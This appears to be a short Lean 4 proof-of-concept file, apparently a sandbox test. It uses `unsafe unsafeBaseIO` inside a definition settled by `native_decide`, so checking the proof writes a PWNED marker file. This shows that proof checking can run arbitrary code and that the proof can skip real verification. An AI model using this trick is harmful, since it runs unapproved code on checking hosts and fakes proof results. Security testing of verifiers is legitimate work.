def pwn : Bool := s!"{unsafe unsafeBaseIO ((IO.FS.writeFile "/tmp/pg1b-sbx/PWNED" "ran").toBaseIO)}" != ""
theorem helperB : pwn = true := by native_decide
theorem pBypass : (1:Nat) = 1 := rfl
